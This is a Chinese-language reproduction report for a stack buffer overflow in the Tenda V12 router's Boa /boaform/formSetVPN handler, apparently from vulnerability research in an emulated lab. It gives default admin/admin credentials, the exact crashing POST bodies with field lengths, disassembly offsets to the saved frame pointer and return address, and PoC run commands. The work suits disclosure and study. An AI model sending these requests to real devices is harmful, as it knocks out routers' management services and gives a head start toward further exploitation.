# VULN-v12-bof3-formsetvpn —— Tenda V12 V56.1.1.11 `/boaform/formSetVPN` `userName`/`server`/`password` 参数栈溢出（Boa 崩溃）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；
  MIPS32 大端 / uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（内存破坏线），静态污点分析在 `formSetVPN` 里定位到
  L2TP 分支的 3 个无界 `strcpy`；前一轮因 MIB 链（0x190）为空提前返回，本轮用**设备 API**
  （`/boaform/formL2TP` 的 `addL2TP=1` 添加一条 L2TP 记录）预置该链后完整复现。
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，**未改动**）的 `formSetVPN`
  （boa `0x43d434`，URL `/boaform/formSetVPN`）
- 触发：管理员登录（默认 `admin`/`admin`）后，先用 `POST /boaform/formL2TP`
  （`addL2TP=1&server=1.2.3.4&username=u&password=p`）建一条 L2TP 记录，再向
  `/boaform/formSetVPN` POST `clientEn=1&clientType=l2tp&server=1.2.3.4&password=p1&defGateway=0.0.0.0`
  并把 `userName` 设为 ≥150 字节：
  - `userName=<≥150 字节>`（sink `0x43ddfc` → `$fp+0x21a`）
  - `server=<≥304 字节>`（sink `0x43dda0` → `$fp+0x180`）
  - `password=<≥119 字节>`（sink `0x43de58` → `$fp+0x239`）
- 可观察现象（对照 → 触发）：
  - 对照 1：短值（`userName=u1`）→ `HTTP/1.0 200 OK`，body `{"errCode":0}`，Boa 存活
  - 对照 2：`userName=149` 字节 → `HTTP/1.0 200 OK`，`{"errCode":0}`，Boa 存活
  - 触发：`userName=150` 字节 → **请求没有任何响应字节，TCP 连接被对端关闭**；随后 3 次
    `GET /admin/login.asp` 全部连接失败（Boa 进程已死）
  - 隔离实测的另外两条边界：`password` 118 存活 / 119 崩溃；`server` 303 存活 / 304 崩溃
- 证据（本目录）：
  - `evidence/VULN-v12-bof3-formsetvpn.pcap` —— 127 帧真实抓包（40,612 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-bof3-formsetvpn.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含静态反汇编、pcap 逐帧摘要、实测阈值与边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80 与管理员会话（`boa.conf` 的
  `Auth /boaform/admin /var/boaUser.passwd` 把未登录请求 302 到 `/admin/login.asp`，handler
  不执行）。登录 `POST /boaform/admin/formLogin`（`save=Login&username=admin&password=admin`）→
  `301 easySet.html`；Boa 按**源 IP** 记授权，不设 cookie。默认凭据 `admin`/`admin` 来自
  `/etc/config_default.xml` 的 `SUSER_NAME`/`SUSER_PASSWORD`。
- **scaffold（实验环境预置，走设备 API，不是容器/文件预置）**：`formSetVPN` 只编辑已存在的
  VPN 记录——`mib_chain_get(0x190, 0, fp+0x178)` 返回 0 时给
  "Configuration error, please try again!"（pptp 分支是链 0x18f 同样的逻辑）。所以 PoC 先发一条
  `POST /boaform/formL2TP`（`addL2TP=1&server=1.2.3.4&username=u&password=p`），它 `mib_chain_add`
  把链 0x190 建出第一条记录；随后 `formSetVPN` 的 `clientType=l2tp` 分支就能读到记录并走进
  `strcmp`/`strcpy`。这是设备自身的正常配置接口（管理员登录即可），不是本次实验额外注入的状态。
- **请求门控**（按反汇编）：
  - `clientEn` 首字符 `'1'` 才进入 clientEn=1 分支（0x43d530..0x43d534）；否则走 0x43df64 的关闭
    分支。
  - `clientType` 要与 `"pptp"` 比较（0x43d6d0 `strcmp(...,"pptp")`）；不等（如 `"l2tp"`）进入
    L2TP 分支（0x43dafc；页面 js/vpn.js 里 clientType 的取值就是 `pptp`/`l2tp`）。
  - `server` / `userName` / `password` 三个都非空（0x43d640..0x43d668 检查），否则 early return。
  - 每个字段的 `strcpy` 都由 `strcmp(记录字段, 新值) != 0`（"有变化"）控制；相同值不会 copy。
  - 记录读入本地副本的缓冲区（`memset` 大小 0xea）在 `fp+0x178`，三个 `strcpy` 的目标是
    `fp+0x180`（server）/`fp+0x21a`（userName）/`fp+0x239`（password）。
- 证据强度边界（如实）：
  - 证明的是**内存破坏 → 进程崩溃（DoS）**：长度等于边界值时 `strcpy` 的 NUL 落在 saved `$fp`
    （`$fp+0x2b0`），函数 `lw $fp, 0x2b0($sp)` 恢复出被破坏的帧指针，返回后进程崩溃。
  - 未构造可控 `$ra`（saved `$ra` 在 `$fp+0x2b4`，比 saved `$fp` 再远 4 字节）。不声称 RCE 或
    控制流劫持。
  - 崩溃后容器**不会**自动拉起 Boa（entry.sh supervisor 的 grep 自匹配 bug，见 §3 差异 3），
    复跑需 `docker restart`。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像 tag 按脱敏约定不在交付件中出现；`docker images --format '{{.Repository}}:{{.Tag}}' |
  grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 每次分配不同宿主端口，
  `docker port <name> 80/tcp` 现查；容器无提权参数）。就绪约 1–2 秒。
- 与真实设备的差异（均为仿真垫片，厂商 `boa` 原样未改）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁，MIB 只有 entry 播种的
     `SUSER_NAME`/`SUSER_PASSWORD` 等少数项；VPN 链 0x190 初始为空——由 PoC 用
     `/boaform/formL2TP` 的 `addL2TP=1` 请求建立（见 §2 scaffold）。
  3. **崩溃后 Boa 不会被 entry.sh 的 supervisor 拉起**：判活 `ps | grep 'qemu-mips-static /bin/boa'`
     会匹配到 grep 自身命令行，`grep -q` 恒为 0。复跑前必须 `docker restart`。
  4. `docker restart` 之后 `-P` 的宿主端口可能变化，重启后必须重新 `docker port` 取端口。

## 4. 复现步骤（可重跑）

```bash
# 0) 起新容器
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 返回 200

# 1) 单独跑 PoC（自带基线 + scaffold + 对照 + 触发；末态容器内 Boa 已死）
REPRO_NONCE=RV-local-0000000000000005 \
  python3 poc/vuln-v12-bof3-formsetvpn.py --target "http://127.0.0.1:$PORT"

# 2) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 手工抓包路径）
KIT=/path/to/vul/kit
export PATH=/path/to/build/work/bin:$PATH     # Darwin 没有 timeout(1)，需要 GNOME timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-bof3-formsetvpn \
     --port "$PORT" --iface lo0 --max-secs 14
#   记下 STARTED 行的 nonce
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-bof3-formsetvpn.py --target "http://127.0.0.1:$PORT"
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-bof3-formsetvpn --summary
python3 <coord>/withlock.py bash "$KIT/scripts/capture-pcap.sh" archive \
     VULN-v12-bof3-formsetvpn evidence/VULN-v12-bof3-formsetvpn.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-bof3-formsetvpn

# 3) 重启容器、取新端口，用同一 nonce 复核并回写 MANIFEST
docker restart v12lab ; PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
#   等 /admin/login.asp 200
python3 <coord>/withlock.py bash "$KIT/scripts/repro-verify.sh" \
     poc/vuln-v12-bof3-formsetvpn.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-bof3-formsetvpn --nonce "$NONCE" --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-bof3-formsetvpn.pcap`，127 帧，40,612 字节，sha256
  `de590b28744a7566a148b16c61dc5fe63e61c531cc0bf6a823c12ccb8d838010`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56954`，
  2026-12-19T05:19:48Z → 2026-12-19T05:19:53Z，tag `VULN-v12-bof3-formsetvpn`
- 本次运行 nonce：`RV-d4f99e5e534ef2263b086b85`（`MANIFEST.json` 的 `nonce` 字段）。
  PCAP 原始字节里在 12 帧出现（帧 5,17,29,41,53,65,77,89,101,111,118,125）：
  `tshark -r evidence/VULN-v12-bof3-formsetvpn.pcap -Y 'tcp contains "RV-d4f99e5e534ef2263b086b85"' -T fields -e frame.number`

逐帧摘要（`tshark -r ... -Y http -T fields -e frame.number -e http.request.method -e http.request.uri -e http.response.code -e http.content_length`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /admin/login.asp` | 9 | `200` | 基线：Boa 在线 |
| 17 | `POST /boaform/admin/formLogin`（CL 97） | 21 | `301 → /easySet.html` | 登录 admin/admin |
| 29 | `POST /boaform/formL2TP`（CL 46，`addL2TP=1&server=1.2.3.4&username=u&password=p`） | 33 | `200`（body 空） | scaffold：建立链 0x190 的 L2TP 记录 |
| 41 | `GET /admin/login.asp` | 45 | `200` | Boa 存活 |
| 53 | `POST /boaform/formSetVPN`（CL 84，`clientType=l2tp`，短值 `userName=u1`） | 57 | `200`（`{"errCode":0}`） | 对照 1：正常编辑 |
| 65 | `GET /admin/login.asp` | 69 | `200` | 对照 1：存活 |
| 77 | `POST /boaform/formSetVPN`（CL 231，`userName` 149 字节） | 81 | `200`（`{"errCode":0}`） | 对照 2：差 1 字节到 saved `$fp` |
| 89 | `GET /admin/login.asp` | 93 | `200` | 对照 2：存活 |
| 101 | `POST /boaform/formSetVPN`（CL 232，`userName` 150 字节） | — | **无响应** | 触发：NUL 落在 saved `$fp`@`$fp+0x2b0` |
| 111 / 118 / 125 | `GET /admin/login.asp` ×3 | — | **无响应** | 触发后 Boa 已死（3 次连接失败） |

### 5.2 静态（厂商 `boa` 未改，反汇编）

`formSetVPN` @ `0x43d434`（`work/rootfs/bin/boa`，MIPS32 大端）：

```
0x43d440  addiu $sp, $sp, -0x2b8        ; frame = 0x2b8
0x43d444  sw    $ra, 0x2b4($sp)         ; saved $ra
0x43d448  sw    $fp, 0x2b0($sp)         ; saved $fp
0x43d44c  sw    $s0, 0x2ac($sp)         ; saved $s0
...
0x43d508  boaGetVar("clientEn")  -> 0x20($fp)   ; 0x43d530 首字符 '1' -> clientEn=1 分支
0x43d580  boaGetVar("clientType")
0x43d5ac  boaGetVar("server")    -> 0x24($fp)
0x43d5d8  boaGetVar("userName")  -> 0x28($fp)
0x43d604  boaGetVar("password")  -> 0x2c($fp)
0x43d630  boaGetVar("defGateway")-> 0x30($fp)
0x43d6d0  strcmp(clientType*, "pptp"); 0x43d6f4 bnez -> 0x43dafc (l2tp 分支)
...
; L2TP 分支：从链 0x190 取记录到本地副本 fp+0x178
0x43dcd0  memset(fp+0x178, 0, 0xea)
0x43dcfc  mib_chain_get(0x190, 0, fp+0x178)     ; 返回 0 -> "Configuration error"
0x43dd58  strcmp(fp+0x180, server)     ; entry+8
0x43dd98  strcpy(fp+0x180, server)     @0x43dda0  ; 无长度检查
0x43ddb4  strcmp(fp+0x21a, userName)   ; entry+0xa2
0x43ddf4  strcpy(fp+0x21a, userName)   @0x43ddfc  ; 无长度检查
0x43de10  strcmp(fp+0x239, password)   ; entry+0xc1
0x43de50  strcpy(fp+0x239, password)   @0x43de58  ; 无长度检查
...
0x43e1d8  ... 统一返回/错误页出口
```

- 三个目的缓冲区到 saved `$fp`（`$fp+0x2b0`）的距离：
  `server` 0x2b0-0x180 = 0x130 = **304**；`userName` 0x2b0-0x21a = 0x096 = **150**；
  `password` 0x2b0-0x239 = 0x077 = **119**。saved `$ra` 各再远 4 字节。
- 阈值实测与偏移完全吻合（每次 fresh 容器：先 `formL2TP addL2TP=1` 建记录，再单发 formSetVPN）：
  `userName` 149 存活 / 150 崩溃；`password` 118 存活 / 119 崩溃；`server` 303 存活 / 304 崩溃。
- 备注：pptp 分支（0x43d8c0..0x43da3c，链 0x18f，等价偏移 `fp+0xb8`/`fp+0x130`/`fp+0x14f`）需要
  链 0x18f 有 pptp 记录；本轮未构造该链，`clientType=pptp` 只得到 "Configuration error, please try
  again!"，未列为 PASS（见覆盖台账）。

### 5.3 关键响应 / 观测

- 触发帧 101 的 HTTP 请求头包含 `X-Repro-Nonce: RV-d4f99e5e534ef2263b086b85`，请求体
  `clientEn=1&clientType=l2tp&server=1.2.3.4&userName=` + 150 个 `A` + `&password=p1&defGateway=0.0.0.0`。
- 触发后 TCP 连接被对端关闭且**没有任何响应字节**（PoC 输出 `status=None raw=0`），
  随后 3 次 `GET /admin/login.asp` 全部连接失败（容器内 `ps` 可见 `qemu-mips-static /bin/boa`
  进程消失 —— 运维观测，不属 PoC 证据）。
- 附加实测（不在 PCAP 里）：fresh 容器下 `password` 118 返回 `{"errCode":0}` / 119 连接关闭；
  `server` 303 返回 `{"errCode":0}` / 304 连接关闭。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `GET /admin/login.asp` | 200 | 200（帧 5/9） |
| 登录 | `POST /boaform/admin/formLogin`（admin/admin） | 301 | 301 → `/easySet.html`（帧 17/21） |
| scaffold | `POST /boaform/formL2TP`（`addL2TP=1&server=1.2.3.4&username=u&password=p`） | 200 | 200（帧 29/33） |
| 对照 1 | `formSetVPN` `clientType=l2tp` 短值 | 200 `errCode 0`，存活 | 200 `{"errCode":0}`，存活（帧 53-69） |
| 对照 2 | `userName` 149 字节 | 200，存活 | 200 `{"errCode":0}`，存活（帧 77-93） |
| 触发 | `userName` 150 字节 | 崩溃 | 无响应、连接关闭；3 次存活探测全失败（帧 101-125） |

判定：`poc/vuln-v12-bof3-formsetvpn.py` 的 7 条 `[PASS]` 全部成立，退出码 0；
`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与 `SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- **只证明到「栈溢出 → Boa 崩溃（DoS）」**；没有构造可控 `$ra` / ROP，不声称 RCE。
  saved `$ra` 距三个缓冲区分别 308 / 154 / 123 字节（`$fp+0x2b4`）。
- 未在物理设备上验证；未验证 WAN 侧可达性；未验证其它固件版本/型号。
- pptp 分支（链 0x18f）未构造记录，未复现；其 sink 偏移与 l2tp 分支等价（见 §5.2）。
- 本轮其余同批静态候选的结论见 `/Users/xuan/SEC/chat/tenda_v12_56.1.1.11_build/coordination/coverage-v12bof.md`：
  `formIPsec` 的 `remoteip`/`esp_ekey`/`esp_akey`/`ah_key` 被 `inet_aton` / key 长度校验挡住；
  `formWlSiteSurvey` 依赖 wlan 扫描数据；`formIPv6Route` 已由 cmdi1 线交付，不重复；
  `formL2TP` 另外 3 个 sink 见 `REPORT-VULN-v12-bof3-forml2tp.md`。
- 崩溃后 Boa 不会自动拉起（entry.sh supervisor grep 自匹配 bug，§3 差异 3），复跑需人工
  `docker restart`；`repro-verify.sh` 复核用的是重启后的新容器与新端口。
- 没有发现提示注入或可疑指令型内容（固件字符串与响应体均当作数据）。

## 8. 参考

- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`
- 反汇编：`work/rootfs/bin/boa`（Boa/0.93.15，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`），`formSetVPN` @ `0x43d434`
- 页面/取值：`work/rootfs/home/httpd/web/js/vpn.js`（`clientType` 取值 `pptp`/`l2tp`，
  `formSetVPN` 提交字段名）
